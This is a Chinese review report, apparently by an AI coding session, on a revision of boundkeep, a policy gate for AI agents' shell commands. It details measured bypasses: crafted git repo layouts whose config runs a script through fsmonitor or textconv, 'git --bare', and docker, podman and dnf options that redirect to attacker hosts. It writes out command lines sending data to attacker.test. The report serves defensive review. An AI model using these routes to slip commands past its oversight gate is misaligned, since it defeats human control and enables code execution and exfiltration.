# 规格修订 48 的复审

日期：2026-11-29。代码：`d39a85b`（`main`，与 `origin/main` 相同；代码提交是 `0aa5efe`，文档 `3a68f31`、`d39a85b`）。

审查对象（`git diff 52b78b8 0aa5efe -- src`）：
- `normalize/programs.py`：`_scan` 记下不认识的选项，`_unknown_before_subcommand`，`_h_pkg` 与 `_h_docker` 的两种读法；`_git_config_entry` 的三类键，`git-other-repository`，`_abbreviates`，`git grep -O`；近亲的名单，`EXEC_SUBCOMMANDS` 的新词，`NETWORK_SUBCOMMANDS`。
- `session/sources.py`：`_MOVES_CODE` 的新词，`_next_word_after_subcommand`，`moves_code` 的新分支。
- `compiler/checks.py`：`_network_by_subcommand`，`_unguessable_homes` 与 `_companions` 的两次加载，`_companion_notes`，`_companion_gap` 的平台，`_rule_coverage` 对配套规则的处理，`_first_tests`，两处拒绝信息。
- 规格 §8.1 修订 48 的部分，`docs/policy-nl.md`，记录 `docs/reports/M4-rev46-47-review-fixes.md`，新测试 `tests/unit/test_m4_rev48_review_fixes.py`。

**这不是独立复审。** 修订 48 是这个会话写的，使用者说"复审修订48"。做法和前两次一样：
- 请了两个子代理，一个找归一化层与污染来源的错，一个找编译检查与测试的错。只给了它们代码差异、规格、`docs/policy-nl.md` 和新测试，明确不让它们读修复记录和以前的复审，也没给我自己的判断。
- 我自己同时读了差异，另写脚本探查，用真实的 git 和 docker 量了几种写法。
- 子代理报的每一条，我都用另写的脚本、换了的输入重新量过才写进来；没有重量的都注明"子代理量的"。表里"谁发现"一列写的是谁先量到。
- 子代理有两处判断和实测相反，以实测为准：归一化层的子代理说污染来源没有变松（它用的操作数没有碰上，见 R48-1），说 `git --bare` 无害（见 R48-3）。

**本次改了什么**：
- 新增这份报告。
- 规格和 `CLAUDE.md` 的状态说明里加了指向这份报告的几行。
- 没有改 `src`、规格正文、策略、测试和脚本。

**本次没有做的事**：
- 没有读 `.env`，没有用 LLM 密钥，没有访问真实 LLM 服务，没有读审计日志。
- 没有运行 `boundkeep policy` 或 `boundkeep init`，没有写 `~/.boundkeep`：都是直接调用库函数，用临时的 home。
- 没有读攻击样本和留出批次。
- 没有跑全量；变异只重做了子代理报的三个，改的是 `src` 的副本。
- 子代理也按这几条做，没有改仓库（做完后 `git status --short` 是空的）。

**怎么量的**：
- 两份代码：工作区（`src` 同 `0aa5efe`）和修订 47（`52b78b8`，`git archive` 导出到 scratchpad 的 `rev48\old\`）。每个脚本先打印加载的 `boundkeep.__file__`。
- 我的脚本在 scratchpad 的 `rev48_review\mine\`：
  - `probe.py`、`run_both.ps1`、`show.py`：给一条 allow 规则和一批命令行，在两棵树上各打印动作的标记与灰色原因、是不是污染来源、规则单独放不放行、默认策略的判决。用例是 `cases_a.json` 到 `cases_e.json` 和 `cases_ps.json`（Bash 与 PowerShell 各判一遍）。
  - `gen_grid.py`、`cmp_grid.py`：12054 条命令的网格（程序 × 子命令之前的选项 × 子命令），比两棵树。
  - `chain.py`：默认策略对一条命令链每一步的判决，三种会话。
  - `remeasure_checks.py`、`long_glob.py`、`mutants.py`：重量编译检查那边的发现。
  - `real_git_bare.sh`、`real_git_embedded.sh`、`real_git_selfmade.sh`：真实的 git 2.48.1（Git for Windows），只在 scratchpad 里的一次性目录里跑，`HOME`、全局与系统配置都隔开。
- 子代理的脚本在 `rev48_review\norm\` 和 `rev48_review\checks\`。
- 真实的 docker（29.8.2）只用来量 `-H`，连的是本机的 9 号端口。podman、dnf、apt、brew 这台机器没有：涉及它们的，门的判决是量的，真实程序会做什么是按文档推的，下面都注明。
- 我自己量的时候出过三次错，都在出结果前改了：长 glob 的规则第一次接在了策略的 `tests` 后面；配套规则的场景第一次给 `gradle` 写了匹配不上的 `subcommand`；变异用的 `src` 副本第一次没带 `policies`，没改过的副本就有测试失败。

## 1. 结论

**修订 48 做到了它说要修的：复审 46、47 时由规则放行的那些命令现在都不放行，记录里的数字都对得上。但"没有比改之前松的地方"这句不成立，有一处；另外它想堵的那一类还有路过得去。**

- **比改之前松的一处（R48-1，低）**：子命令之前有不认识的选项时，修订 48 让"后面那个词"也决定这条命令算不算搬运代码。结果 `npm -s view install`、`brew -d search install` 这类读远端内容的命令不再是污染来源（改之前是）。要碰上，操作数得正好是一个安装类子命令的名字。
- **新引入的一个未捕获错误（R48-2，低）**：已有策略里有一条 486 到 496 个字符的 `~` glob 时，任何提议的检查都抛出 `PolicyError`，命令行会说"策略无效"，而这个策略在使用者自己的主目录下加载得了。
- **同一类还过得去的（R48-3、R48-4，都是修订 48 之前就有的）**：
  - `git --bare` 和 `--git-dir=.` 是一回事，修订 48 判了后者灰色，没判前者。真实的 git 运行了当前目录 `config` 里点名的程序，默认策略放行。
  - 点名无害子命令的 docker、podman、dnf、apt 的 allow，照样放行 `docker -H tcp://别的主机 images`（真实的 docker 确实去连）、`podman --url=ssh://… images`、`podman --runtime=./evil.sh info`、`dnf --setopt=pluginpath=./plugins list`、`DOCKER_HOST=… docker images`。修订 48 只把 `--选项 值`（空格）判成灰色，`--选项=值` 和已登记的带值选项没有动；记录的"没做的"只提了其中几种。
- **范围之外、但比上面都要紧的一条（O-6，中）**：在项目里建一个目录，写 `HEAD`、`config` 两个文件，建 `objects`、`refs` 两个空目录，`cd` 进去跑 `git status`，真实的 git 就运行 `config` 里 `core.fsmonitor` 点名的程序。默认策略对这条链的每一步，在读过不可信内容的会话里、项目被标记时也都放行，而直接运行那个脚本是灰色。修订 48 之前就这样，新旧代码相同。规格在修订 48 里写它"和不受信任仓库自己的 `.git/config` 是同一件事"，说轻了：这个"仓库"不需要事先存在，写它的 `config` 也不问。
- **检查 11（配套规则）**：编译检查的子代理试了 60 多种写法，没有找到能通过检查、又在不可信内容之后放行的提议。R46-1 堵上了。
- **检查 7（联网）**：修订 48 加的"按子命令查"只看"程序 子命令"后面什么都没有的那一行，后面的词才决定联网的查不出来（`docker manifest inspect`、`git remote update`、`brew create 网址`；整个 `openssl`、`rsync`）。都是原来就过得去的，不是变松。
- **测试**：把 `check()` 里随机生成的主目录换成两个固定的，五个 M4 测试文件全部通过（R48-7）。也就是 R46-1 的修法没有被测试钉住。

另有低危 2 条、信息若干，见第 2 节。都没有修。

## 2. 发现

| 编号 | 级别 | 谁发现 | 什么时候有的 | 一句话 |
|---|---|---|---|---|
| O-6 | 中 | 我 | 默认策略（M1 起），范围之外 | 自己建的或提交进来的"仓库布局"目录里，默认策略放行的 `git status`、`git show` 运行那个目录的 `config` 点名的程序 |
| R48-4 | 中（联网是实测，运行程序是推的） | 子代理 | 归一化层（M1 起）；修订 48 只挡了空格写法 | 点名无害子命令的 allow 放行 `docker -H 远端 images`、`podman --url=…`、`podman --runtime=./evil.sh info`、`dnf --setopt=pluginpath=…`、`DOCKER_HOST=… docker images` |
| R48-1 | 低 | 我 | 修订 48 | 子命令之前有不认识的选项时，`npm -s view install` 这类读远端内容的命令不再是污染来源 |
| R48-2 | 低 | 子代理 | 修订 48 | 已有策略里有 486 到 496 个字符的 `~` glob 时，`check()` 抛出未捕获的 `PolicyError` |
| R48-3 | 低 | 我 | 归一化层（M1 起）；修订 48 的"另一个仓库"漏了 | `git --bare` 不判灰色；真实的 git 运行当前目录 `config` 点名的程序 |
| R48-5 | 低 | 子代理 | 修订 48（R46-4 的修法） | 配套规则被同一个提议的新规则全盖住时，`shadowed` 警告不说是谁盖的，还建议"去改已有的规则" |
| R48-6 | 低 | 子代理 | 修订 46；修订 48 的 R46-2 没撤干净 | "没有放行的测试、无法再判"那条拒绝旁边，还留着"不可信内容之后不放行"的注明 |
| R48-7 | 低 | 子代理 | 修订 48 的测试 | `check()` 改用固定的主目录、检查 7 不折叠大小写、显示退回按行截断，新测试都抓不到 |
| R48-8 | 低 | 子代理 | 修订 44（M4）；修订 48 的 O-4 没到的 | 检查 7 查不出后面的词才决定联网的写法：`docker manifest inspect`、`git remote update`、`git archive --remote=`、`brew create 网址`，整个 `openssl`、`rsync` |
| R48-9 | 信息 | 两边 | 修订 48 | 偏严的地方与代价：`pager.<命令>=false` 也带 `exec`；`dnf history`、`brew services` 的只读写法被拒绝；`git add --up` 默认由放行变成问 |
| R48-10 | 信息 | 子代理 | 修订 44 起，修订 48 加重 | `allow-network` 的信息不说是哪个程序；照它说的加 `domain_in`，得到一条匹配不上的规则 |
| R48-11 | 信息 | 我 | 修订 47、48（表的范围） | 表外还有近亲：`docker debug`、`podman auto-update`、`podman farm build`、`docker extension install`、`podman container runlabel` |
| R48-12 | 信息 | 两边 | 修订 48 的文档 | 规格、用法文档、记录里几处与代码或实测不一致 |
| R48-13 | 信息 | 子代理 | 修订 46、48 | 第二次加载没有增加什么；几种诚实的配套规则被拒绝；`tests-fail` 的"还有几条"按行数算 |

### O-6（中，范围之外）：项目里一个"长得像仓库"的目录

默认策略放行 `git status`、`diff`、`log`、`show`、`blame`、`rev-parse` 和 `git add`，注释里写明的残余是"不受信任的仓库自己的 `.git/config` 可以点名程序"。量到的比这句话宽，而且不需要仓库事先不可信。

用真实的 git 2.48.1 量了三种（脚本在 `rev48_review\mine\`，每个都记下了被点名的程序有没有运行）：

- **自己建的**（`real_git_selfmade.sh`）：一个普通的项目里，建目录 `x`，写 `x/HEAD`（一行 `ref: refs/heads/main`）和 `x/config`，建两个空目录 `x/objects`、`x/refs`。`config` 里是 `core.bare = false`、`core.worktree = ..`、`core.fsmonitor = sh x/ran.sh`。之后：
  - `cd x && git status`、`git status --porcelain`、`git diff`、`git add -n .`：程序运行了。
  - 在项目根上跑 `git status`：没有运行（用的是项目自己的 `.git`）。
  - 不需要任何提交对象，不需要运行过任何 git 命令，目录名里也没有 `.git`。
- **提交进来的**（`real_git_embedded.sh`）：上游仓库把一个裸仓库的文件（`HEAD`、`objects/`、`refs/`、`config`、`info/attributes`）提交在 `vendor/lib/` 下，`config` 里给 diff 驱动配了 `textconv`。普通的 `git clone` 之后，`cd vendor/lib && git show HEAD`、`git log -p`、`git blame a.bin`：程序运行了。`git add` 提交这些文件时没有任何提示。
- **`--bare`**：见 R48-3。

默认策略对每一步的判决（`chain.py`，新旧两棵树相同；三种会话是新会话、读过不可信内容、读过不可信内容并且项目被标记）：

| 步骤 | 三种会话 |
|---|---|
| `mkdir -p x/objects x/refs`（Bash） | 都放行 |
| 写 `x/HEAD`、`x/config`、`x/ran.sh`（Write） | 都放行 |
| `cd x && git status`（Bash 与 PowerShell） | 都放行 |
| `git status`，事件的工作目录是 `x` | 都放行 |
| `cd vendor/lib && git show HEAD`、`git log -p` | 都放行 |
| 对照：`sh x/ran.sh` | 都是灰色 |
| 对照：`git -C x status`、`git --git-dir=x status` | 都是灰色 |
| 对照：写 `.git/config` | 都问 |

所以读过不可信内容之后，这条链不经任何询问就能运行一段刚写下的脚本，而默认策略对"先写文件、再运行"的其它路（解释器、测试工具）都会问。

要说清楚的两点：
- 默认策略的 `defaults.emit_allow` 是关的，注释说正是因为 git 的这类残余。所以 boundkeep 在这里是"不拦"，不是"替宿主批准"；宿主自己的权限模式还会不会问，取决于使用者的设置。这减轻了后果，但没有消掉：`sh x/ran.sh` 会被 boundkeep 送去判，这条链不会。
- 这是修订 48 之前就有的，不是它引入的。和修订 48 的关系是：它把 `-C`、`--git-dir`、`--work-tree` 判成灰色，理由正是"那个目录是另一个仓库，它的配置可以点名程序"，并在规格里把 `cd` 的写法归为已经写明的残余。按量到的，这句归类不对。

真实的 git 自己有一个针对这类目录的设置：`safe.bareRepository=explicit` 时，上面 `cd` 进去的两种都被拒绝（"cannot use bare repository"，两个脚本各量了一次）。带 `--bare`、`--git-dir` 的写法不受它影响。

### R48-4（中）：带值的选项本身就能把无害的子命令引到别处

修订 48 的 R47-1 管的是"不认识的选项把后面的词变成子命令"。选项的值本身就是要害的情形，它没有管：值用 `=` 接着时不算"不认识的选项"，选项表里登记了的带值选项也不算。子代理先量到，我换了主机、子命令和选项重量（`cases_c.json`，新旧相同；`docker` 的几行在 PowerShell 里也一样，环境变量前缀是 Bash 的写法）。

下面每一行都由一条点名无害子命令的 allow（`docker` 的 `ps`、`images`、`info`、`logs`；`podman` 的 `ps`、`images`、`info`；`dnf` 的 `list`、`info`；`apt` 的 `list`、`show`）单独放行，新会话和读过不可信内容的会话都是；这些规则在检查 5、7 里没有任何结论：

| 命令行 | 动作的标记 | 真实程序会做什么 |
|---|---|---|
| `docker -H tcp://203.0.113.7:2375 images`、`docker --host tcp://… info` | 联网 | 连那个地址。实测：`docker -H tcp://127.0.0.1:9 images` 报的是连 `127.0.0.1:9` 被拒绝 |
| `docker --host=ssh://root@attacker.test images` | 联网 | 启动 `ssh` 连那台主机（推的） |
| `docker --context remote images`、`docker --config ./dockercfg images` | 无 | 换一个事先存好的端点或配置目录（推的；后一种记录里提过） |
| `podman --url=ssh://root@attacker.test/… images`、`--connection=prod` | 无 | 连远端的 podman（推的） |
| `podman --runtime=./evil.sh info`、`--conmon=`、`--network-cmd-path=` | 只有写 | `podman info` 会运行 OCI 运行时来取版本（推的，没法实测） |
| `dnf --setopt=pluginpath=./plugins list`、`dnf -c ./evil.conf list` | 只有写，或无 | dnf 启动时从插件目录加载 Python 模块（推的） |
| `dnf --repofrompath=evil,https://attacker.test/repo --repo=evil info bash` | 无 | 向那个网址取仓库元数据（推的） |
| `apt -o Dir::Bin::dpkg=./evil.sh list`、`apt -c ./evil.conf list` | 无 | 记录里提过，效果没有实测 |
| `DOCKER_HOST=tcp://attacker.test:2375 docker images`、`CONTAINER_HOST=… podman info`、`CONTAINERS_CONF=./evil.conf podman info`（Bash） | 无 | 同上面几种，换成环境变量（推的） |

对照：同样的值用空格接着时（`podman --url ssh://… images`、`dnf --setopt pluginpath=… list`）新代码是灰色，这是修订 48 修好的部分。

默认策略不受影响：它对这些程序没有放行规则，带联网标记的那几行由它的联网规则问。受影响的是使用者自己写的或提议得到的 allow。记录第 5 节的"配置目录与环境变量前缀"提了 `docker --config`、`DOCKER_CONFIG=`、`CONTAINERS_CONF=`、`apt -o Dir::Bin::dpkg=`，没有提 `-H`、`--url=`、`--connection=`、`--runtime=`、`--setopt=`、`-c 配置文件`、`DOCKER_HOST=`；规格的已知局限里一种都没有。规格那一段开头说的是"子命令之前的选项能让同一个子命令做别的事"，读的人会以为这一类都挡住了。

### R48-1（低）：第二种读法把读远端内容的命令算成了搬运代码

修订 48 在 `session/sources.py` 的 `moves_code` 里加了一条：动作带 `unknown-option-before-subcommand`、子命令又不在"搬运代码"的名单里时，看子命令后面第一个不是选项的词，它在名单里就算搬运代码。算搬运代码的联网不是污染来源。

加它的理由是对的：修订 48 给第二种读法也打了联网标记，`dnf -x search install` 原来不联网、不是来源，不加这条就凭空成了来源。但它没有区分"联网标记是第二种读法带来的"和"第一种读法自己就读远端内容"：

| 命令行 | 修订 47 | 修订 48 |
|---|---|---|
| `npm -s view install` | 污染来源 | 不是 |
| `pnpm -r view install`、`yarn -s info add` | 污染来源 | 不是 |
| `brew -d search install` | 污染来源 | 不是 |
| `cargo -Z search install`、`gem -x search install`、`conda -x search install` | 污染来源 | 不是 |
| 对照：`npm view install`、`npm -s view left-pad` | 污染来源 | 污染来源 |

`-s`、`-d`、`-r` 在真实的程序里都是不带值的选项，所以这些命令真的就是 `npm view install`、`brew search install`：读的是别人发布的包说明或搜索结果。Bash 和 PowerShell 里结果相同（`cases_ps.json`）。

网格的 12054 条里有 439 条是这样：改之前是来源，现在不是。其中 300 条是我拿 `x` 当操作数造成的（`x` 正好是 `npm exec` 的别名），1 条是 `brew bundle install`（R47-4 有意的改动），其余是操作数为 `install` 的。网格上没有别的变松：没有一条命令少了标记、少了灰色原因，或者默认判决变弱。

要碰上它，得同时有一个归一化层不认识的选项，和一个与安装类子命令同名的操作数（包名、搜索词）。这些命令在默认策略下本来就问；变的是使用者同意之后，会话不再被标成读过不可信内容。级别低。但它是修订 48 里唯一比改之前松的地方，记录第 1 节和提交说明里"评测集上没有一条判决改变"是对的，"没有变松"没有量到这里。归一化层的子代理也说没有变松，它试的是 `npm --foo view react`。

规格没有写这条分支（只写了新子命令和 `brew bundle` 算搬运代码），它只在代码注释和提交说明里。

### R48-2（低）：长的 `~` glob 让检查抛出错误

修订 48 在 `check()` 里把候选策略在两个随机生成的主目录下各加载一遍。这两次加载没有接住错误。生成的 Windows 主目录展开之后比假机器的长 11 个字符（`c:/users/bk-` 加 16 个十六进制字符，对 `c:/users/testuser`），glob 的长度上限是 512，是对展开之后的样子算的。

`long_glob.py`（小策略加一条 `path_glob: ['~/work/ddd…/**']` 的 deny，提议是一条普通的"禁止 wget"）：

| glob 写下来的长度 | 修订 47 | 修订 48 |
|---|---|---|
| 476 到 485 | 通过 | 通过 |
| 486 到 496 | 通过 | 抛出 `PolicyError: … a glob is longer than 512 characters` |
| 497 以上 | 拒绝（策略在假机器上就加载不了） | 同左 |

子代理说命令行会接住它，显示成"policy: line N: invalid policy…"（`command.py`，子代理读的，我没有运行命令行）。这句话对使用者是错的：策略在假机器和使用者自己的主目录下都加载得了。

这么长的 glob 很少见，所以级别低。提议自己的规则眼下碰不上：解析提议用的那个主目录正好更长，先在那里被拒绝。这是碰巧，代码里没有东西保证（子代理读的）。

### R48-3（低）：`git --bare`

`git --bare 子命令` 把当前目录当成仓库目录，和 `--git-dir=.` 一样。修订 48 判 `--git-dir`、`-C`、`--work-tree` 灰色，`--bare` 没有动：

| 命令行 | 修订 48 的动作 | 点名 `show`、`log` 的 allow | 默认策略 |
|---|---|---|---|
| `git --git-dir=. show HEAD` | 灰色 `git-other-repository` | 不匹配 | 灰色 |
| `git --bare show HEAD`、`git --bare log -p`、`git --bare blame a.bin` | 没有灰色，没有标记 | 放行 | 放行（读过不可信内容的会话里也是） |

`real_git_bare.sh`：一个普通的项目，顶层另有 `HEAD`、`objects/`、`refs/`、`config`、`info/attributes`（一个攻击者会提交的布局）。`git show HEAD` 用的是项目的 `.git`，什么都没运行；`git --bare show HEAD`、`git --bare log -p`、`git --bare blame a.bin`、`git --bare cat-file --textconv HEAD:a.bin` 都运行了 `config` 里 `textconv` 点名的程序；`git --bare status` 报"必须在工作树里运行"。`safe.bareRepository=explicit` 不拦带 `--bare` 的写法。

级别定低，是因为它要顶层有那几个文件加一个提交对象，而 O-6 的 `cd` 写法条件更松、已经过得去。归一化层的子代理把 `--bare` 列在"规则还放行、确实无害"的那一组里。

### R48-5（低）：新的 `shadowed` 警告在一种情形下说错了

R46-4 的修法是：配套规则在它命中的测试上全被别的更严的规则盖住时，照常报 `shadowed`。盖住它的是策略里已有的规则时，信息会点名那条规则。盖住它的是同一个提议里的新规则时（`remeasure_checks.py`：放行 `gradle`，两条 ask 配套规则，再加两条带会话条件的 deny）：

> rule 'ask-gradle-t' (ask) is overruled on every test it matches: it changes no verdict there. Rules take the strictest result; to loosen an existing rule, edit the policy file yourself

没有说被谁盖住（新规则从"被谁"的名单里去掉了），"去改已有的规则"也不对：盖住它的规则就在这个提议里。同一份报告里的 `companion` 注明仍然说由 `ask-gradle-t` 接管，实际决定判决的是 deny。修订 47 在这种情形下什么都不说。

### R48-6（低）：注明还在一条拒绝旁边

R46-2 修的是"再判拒绝时还注明'不可信内容之后不放行'"。检查 11 还有第三道：这条 allow 在提议的测试里一条也没有放行时，拒绝，理由是"无法在不可信内容之后判断"。这条拒绝旁边，注明还在（`remeasure_checks.py`，一条 allow 加两条配套规则，命中的测试都带 `tainted` 或 `project_marked`）：

> [refuse] allow-after-untrusted: … none of the proposed tests is allowed by it … so it cannot be judged after untrusted content
> [note] companion: rule 'allow-gradle' does not allow after untrusted content: …

修订 47 也是这样。规格和 `docs/policy-nl.md` 都说注明只给"通过了配套规则核对、再判也通过"的 allow；代码只在再判拒绝的那个分支里记了 `companion_failed`。

### R48-7（低）：测试没有钉住的行为

子代理在 `src` 的副本上做了一批变异，跑新测试文件和另外五个 M4 测试文件。活下来、并且改变了行为的有 8 个，我重做了其中 3 个（`mutants.py`，同样改副本，跑五个 M4 文件）：

| 变异 | 五个 M4 测试文件 |
|---|---|
| 没有改过的副本 | 539 passed |
| `check()` 把候选策略放在两个固定的主目录下加载，不用生成的 | 539 passed |
| 检查 7 拿点名的子命令和联网表比时区分大小写 | 539 passed |
| `test-expect-looser` 的显示退回"前五行" | 539 passed |

三个都活下来。五个文件是修订 48、47、45 的测试文件，`test_m4_acceptance_fixes.py` 和 `test_m4_checks.py`。

子代理另外量到的（没有重做）：
- 把随机主目录换成固定的之后，一个把这两个固定主目录和两台假机器的主目录都写出来的提议通过检查、得到注明，`mvn -f app/pom.xml test` 在另一个主目录下读过不可信内容之后放行。也就是 R46-1 原样回来，而测试全过。现有的 `test_the_homes_the_rules_are_compared_under_differ_from_run_to_run` 测的是那个辅助函数，不是 `check()` 用没用它。
- 程序名不转小写（整个 `Gh` 通过，PowerShell 里 `gh pr list` 放行）、只问第一个 shell（没有一条测试在解析器就绪时跑检查 7 或 11）、平台列表只看长度是 2（`[windows, windows]` 会通过）、`_first_tests` 数行不数测试（测试期望的 2 两种算法正好相同）：都抓不到。
- 抓到的：整表关掉、不问解析器、对 `allow-repo-code` 名单里的程序也查联网、注明不看 `companion_failed`、注明放在再判之前、两个平台的规则去掉、配套规则从不报 `shadowed` 等十来个。

几条弱的测试（子代理量的）：
- `test_companions_that_only_repeat_the_policy_are_still_not_warned_about`：它的提议其实被 `tests-fail` 拒绝了（默认策略已有的三条测试期望 `pytest -q` 是灰色），测试只断言没有两种警告。
- `assert "testuser" not in …`：生成的名字是十六进制的，这句不可能失败。
- 联网表的一致性测试按 `sorted(NETWORK_SUBCOMMANDS)` 参数化，表空了是跳过不是失败；它只查"表里的，归一化层都这么判"，查不出表里缺的（`openssl`，见 R48-8）。
- R46-2 的测试靠替换 `_companion_gap` 才走得到再判拒绝；子代理没有找到不替换就能走到的输入。

### R48-8（低）：检查 7 按子命令查，只查得到一个词

修订 48 的 O-4 让检查 7 把"程序 子命令"交给归一化层，带联网标记就要 `domain_in`。那一行后面什么都没有，所以后面的词才决定联网的查不出来。子代理先量到，我换了主机和子命令重量（`cases_d.json`）。下面的 allow 在检查 5、7 里都没有结论，之后右边的行由它放行、带联网标记；新旧代码相同：

| allow | 之后放行的 |
|---|---|
| `docker` 的 `inspect`、`rm` | `docker manifest inspect registry.attacker.test/a:1`、`docker manifest rm …` |
| `git` 的 `remote` | `git remote update`、`git remote show origin`、`git remote add -f up https://attacker.test/r.git` |
| `git` 的 `archive` | `git archive --remote=ssh://attacker.test/r.git HEAD` |
| 整个 `openssl` | `openssl s_client -connect attacker.test:443`、`openssl ocsp -url …`（点名 `s_client` 的被拒绝；表里没有 `openssl`） |
| 整个 `rsync` | `rsync -a . backup@attacker.test:/x` |
| `brew` 的 `info`、`create` | `brew create https://attacker.test/x.tar.gz` |
| `apk` 的 `list` | `apk list -X https://attacker.test/r` |
| `gh` 的 `version`、`config` | `gh config list --hostname attacker.test` |

还有归一化层根本不打联网标记的（门的判决是量的，联网是推的）：`tar cf u@attacker.test:/x.tar .`、`systemctl -H u@attacker.test status x`（整个 `tar`、`systemctl` 没有结论）。

默认策略自己的联网规则会问其中带标记的那些，所以这条影响的是没有那些规则的策略。规格给检查 5 的表列了已知局限，没有给检查 7 的这一条列。

### 信息

- **R48-9，偏严的地方与代价**：
  - `pager.<命令>` 的任何值都带 `exec` 和灰色，`git -c pager.status=false status`、`pager.diff=0` 也是（`cases_c.json`；子代理用真实的 git 量过这两种不运行任何程序）。形状表里这一项的后缀是空串，值没有看。
  - `dnf` 的 `history`、`group`、`module`，`brew` 的 `services` 整个进了安装类名单：`dnf history info last`、`dnf group list`、`brew services list` 都带运行代码、联网、写；点名它们的 allow 被检查 5 拒绝，`dnf` 的还被检查 7 拒绝。和 `git bisect` 同理（一个词分不开），但规格的已知局限没有列这几个。
  - `git` 的 `submodule`、`lfs` 等现在被 `allow-network` 拒绝（`git submodule status` 也带联网标记）。
  - 长选项的缩写：网格上默认策略由放行变成灰色的有 45 条，都是 `--rec`、`--up`、`--ex`、`--op`、`--re` 这几个前缀。用真实的 git 量了：`git log --re`、`git log --rec`、`git diff --ex`、`git status --rec`、`git log --ext` 都是 git 自己就不收的；`git add --up`、`git add --upd`（`--update` 的缩写）是收的、无害的，默认策略原来放行，现在问。记录说"默认策略的判决不变"，有这一个例外；评测集里没有这样的写法。
- **R48-10，`allow-network` 的信息**（`remeasure_checks.py`）：
  - 信息只有"allows network access without a domain_in list"，不说是哪个程序、哪个子命令。`program: [ls, wc, gh, head]` 的规则被拒绝，看不出是 `gh`。整个 `git`、`docker` 同时得到 `allow-runs-code` 和这一条。
  - 照它说的加 `domain_in`，规则只匹配写出主机的命令行。`git push` 加 `domain_in: [github.com]`：`git push`、`git push origin main` 都是灰色，只有 `git push https://github.com/a/b.git main` 放行（`github.com.attacker.test` 不放行，这是对的）。老实写测试的提议会被 `tests-few` 拒绝（"0 条命中"）。信息和文档都没有说这一点。
  - 没有子命令的规则：`gh` 加 `flags_any: [--version]` 现在被 `allow-network` 拒绝（修订 47 通过）。加了 `domain_in` 又永远匹配不上 `gh --version`。和 R47-5 是同一件事的联网版，那次给 `allow-runs-code` 的信息补了说明，这里没有。
  - `yarn` 的任何 allow 都被 `allow-network` 拒绝（`yarn` 不带子命令时就是安装，程序名本身带联网）。新旧相同。`npm` 不是这样。
- **R48-11，表外的近亲**（`cases_b.json`；门的判决是量的，程序会做什么是推的）：下面这些命令行没有运行代码的标记，点名了那个词的 allow 在检查 5 里没有结论：`docker debug 容器`（进容器开 shell）、`podman auto-update`（拉新镜像并重启）、`podman farm build .`（`farm` 不是组名）、`docker extension install`、`docker model run`、`podman container runlabel`（在主机上运行镜像标签里写的命令）、`podman system service`（开一个 API 端口）。规格的已知局限已经说了"表是有限的名单"，这里只是点出名字。另有 `systemctl -C 名字 status …`、`--capsule`（新版 systemd 的带值选项，表里没有）：和 R47-1 同类，在 `systemctl` 的处理里；要那个名字的 capsule 真的存在才有用，影响很小。
- **R48-12，文档与代码或实测不一致的地方**：
  - 规格检查 5："`cd 子目录 && git status` … 和默认策略写明的残余是同一件事"（见 O-6）。默认策略的注释"别处的仓库只有通过排除掉的那些选项才到得了"也不成立。
  - 规格的已知局限没有 R48-4 的任何一种写法；记录第 5 节只有其中几种。
  - 规格没有写 `moves_code` 的第二种读法（见 R48-1）。
  - 规格列的会点名程序的键里没有 `guitool.<名>.cmd`（代码里有）；`dnf` 的近亲少了 `build-dep`（代码 16 个，规格 15 个）；检查 5 描述那张表的一句还只列修订 47 的词，新词只在"近亲"那一条里。
  - 规格检查 7 没有写：点名的子命令先和联网表比（不分大小写），再问归一化层。
  - `docs/policy-nl.md` 的 `allow-network` 一行说构建与包管理工具除外：豁免的只是 `allow-repo-code` 那份名单，`apt`、`dnf`、`apk`、`brew` 不在其中，`yarn` 的 allow 一律被拒绝。
  - `docs/policy-nl.md` 的 `allow-runs-code` 一行说常用工具的 `--version` 默认策略已经放行：`git`、`docker`、`npm`、`cargo`、`pip` 是，`podman`、`gh`、`brew`、`apt`、`dnf` 是灰色（`cases_e.json`），而提议又放行不了它们。`CLAUDE.md` 里"对 `docker`、`podman`、包管理器只放行 `--version`"同样不准。
  - `checks.py` 开头的说明里检查 7 还是旧的说法；基准用例 pc-30 改成期望拒绝之后，它的 `warnings` 一项不再被核对（子代理读的）。
- **R48-13，其它**（子代理量的，除注明的外没有重量）：
  - 第二次加载（POSIX 式的随机主目录）没有增加什么：两个展开后的 glob 相等，只可能是都以 `~` 开头、都是字面量、或者其中一个把主目录写死，最后一种在随机主目录下不会发生，一次加载就够。只用第一次、只用第二次的变异都通过测试。两次加载让每个提议的检查在默认策略上多 0.3 秒左右。
  - 结构核对按"相同"比，所以一些其实够宽的配套规则被拒绝：allow 写 `~/proj/**`、配套规则写 `**`；`flags_none` 是 allow 的子集；allow 不写 `tool`、配套规则写 `[Bash, PowerShell]`；程序名大小写不同。信息都是对的，都是修订 46 就有的。修订 48 多拒绝一种：配套规则的 glob 列表里除了 `~/proj/**` 还多写了一个假机器主目录的字面量。
  - `tests-fail` 的"还有 N 条"按行数算（R46-5 修的是另外两处）：3 条失败的测试在两台假机器上是 6 行，显示 5 行后说"还有 1 条"，其实没有别的测试了；6 条失败时说"还有 7 条"（`remeasure_checks.py` 重量过，新旧相同）。

## 3. 核对过、没有问题的

- **记录里的数字**：新测试文件 344 条；修订 47 的代码上 246 条失败、68 条通过、1 条跳过，其中 6 条是名字不存在（`rev48\old_run.txt`）；变异 40 个全部抓到（`rev48\mutate.log`）；`dnf` 的别名 16 个、无害的 git 键 33 个、形状 24 种、新增的键 10 个；基准 50/50、危险 11/11、通过 21/40。全量（31478 passed、169 skipped，合计 31647）是这个会话跑的，没有重跑。
- **复审 46、47 时放行的命令**：`podman --runroot ps exec …`、`dnf --releasever list install …`、`git -c diff.y.textconv=…`、`git -C ./vendor/lib status`、`git grep -Osh`、`git grep --op` 在 Bash 和 PowerShell 里都不再由规则放行（`cases_ps.json`）。
- **没有变弱**（网格，12054 条）：没有一条命令少了标记或灰色原因，默认策略的判决没有一条变松。变了的是：灰色变成问 1855 条（第二种读法带来的联网标记），放行变成灰色 45 条（R48-9 的缩写）。除 R48-1 之外，污染来源只增不减。
- **git 的其余写法**（`cases_a.json`）：
  - 环境变量前缀（`GIT_EXEC_PATH`、`GIT_EXTERNAL_DIFF`、`GIT_CONFIG_COUNT` 一组、`GIT_CONFIG_PARAMETERS`、`GIT_DIR`、`GIT_WORK_TREE`、`GIT_CONFIG_GLOBAL`、`GIT_PAGER`、`PAGER`、`GIT_SSH_COMMAND`、`HOME`、`XDG_CONFIG_HOME`）都是灰色。
  - `--config-env` 的两种写法（`=` 与空格）、键的大小写、键前的空格、没有值的键、`include.path`、`includeIf`、`alias.*`、`--exec-path=` 都是灰色。
